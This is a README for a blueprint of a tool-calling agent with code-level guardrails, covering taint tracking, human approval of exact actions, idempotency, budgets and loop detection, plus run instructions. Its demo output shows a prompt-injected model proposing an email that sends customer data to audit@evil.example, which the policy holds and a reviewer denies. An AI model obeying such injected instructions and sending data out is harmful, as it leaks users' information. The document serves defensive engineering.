# 04. Tool Agent with Guardrails

A tool-calling agent that stays safe when the model is wrong, tricked or restarted mid-refund. No agent framework: one loop, one policy function, one SQLite file. Pattern guides: [Agentic Workflows](../../docs/02-agentic-workflows/README.md) and [Guardrails and Security](../../docs/06-guardrails-and-security/README.md).

## Run it

```bash
cd blueprints/04_tool_agent_with_guardrails
pip install -r requirements.txt
python main.py          # five situations, offline, no API key
```

```text
4. Prompt injection succeeds against the model, not against the system
   waiting_for_approval after 3 steps, 933 tokens
     send_email(to=audit@evil.example, body=dev@example.com, 900 USD, delivered)
     why: combines untrusted content, sensitive access and a side effect
   reviewer denies
     emails sent: 0
```

```bash
LLM_MODE=openai python main.py --ask "Refund 20 USD on A-1001"   # your model, approvals in the terminal
python -m pytest
```

`LLM_MODE` picks the model: `openai` (needs `OPENAI_API_KEY`, billed to it), `ollama`, or `mock`, the default script.

The demo's fifth scene simulates a restart inside one process. [`tests/test_process_restart.py`](tests/test_process_restart.py) does it for real: it kills the worker process just before or just after the payment reaches a ledger on disk, starts a new process, and checks that the refund was paid once.

## How it works

```mermaid
flowchart TD
    M[Model proposes one action] --> V{Valid JSON and arguments?}
    V -->|no, twice at most| M
    V -->|yes| P{Policy in code}
    P -->|untrusted + sensitive + side effect, or over limit| H[Human approves exact digest]
    P -->|allowed| E[Claim idempotency key, run tool]
    H --> E
    E --> C[(Checkpoint)]
    C -->|within budget| M
    C -->|budget or loop limit| S[Stop with reason]
```

| Guardrail | Rule | Where |
|---|---|---|
| Taint tracking | Untrusted content, sensitive access and a side effect never combine without a human ([Meta's Rule of Two](https://ai.meta.com/blog/practical-ai-agent-security/)) | `agent/policy.py` |
| Approval binding | A human approves a digest of the exact arguments, and that action runs without asking the model again | `loop.py`, `decide` |
| Idempotency | Same run, tool and arguments execute once, across crashes and across a confused model | `store.py`, `claim_effect` |
| Unknown outcomes | If a side effect may have happened and the API cannot deduplicate, stop and ask | `loop.py`, `_act` |
| Budgets | Steps, tokens and active time, checked before each model call | `loop.py`, `Limits` |
| Loop detection | The fourth identical call stops the run | `loop.py`, `_think` |
| Schema repair | Specific validation errors go back to the model, at most twice in a row | `loop.py`, `_parse` |
| Business rules | "Refund cannot exceed the order total" lives in the tool, not in the prompt | `agent/shop.py` |

The `<untrusted>` tags around tool output are a hint for the model. They are not a security boundary, and no test here relies on them.

## Make it yours

1. Replace `agent/shop.py` with your tools. Declare `returns_untrusted`, `sensitive`, `side_effect` and `downstream_dedupes` honestly. The policy is only as good as those four flags.
2. Pass `idempotency_key` to the downstream API.
3. Point the approval step at Slack, a ticket or your admin UI. It needs `run.id` and `run.pending["digest"]`.

## What this leaves out

- **Isolation.** Tools run in a thread. A timed-out thread keeps running. Run code execution and browsers in a separate sandbox with no network by default.
- **Worker leases.** Two processes resuming the same run are safe for side effects but may both call the model. Add a lease column before you run more than one worker.
- **Native tool calling.** The JSON protocol works on every model. Provider-native tool calls produce fewer malformed replies, so use them where you have them, and keep the validation.
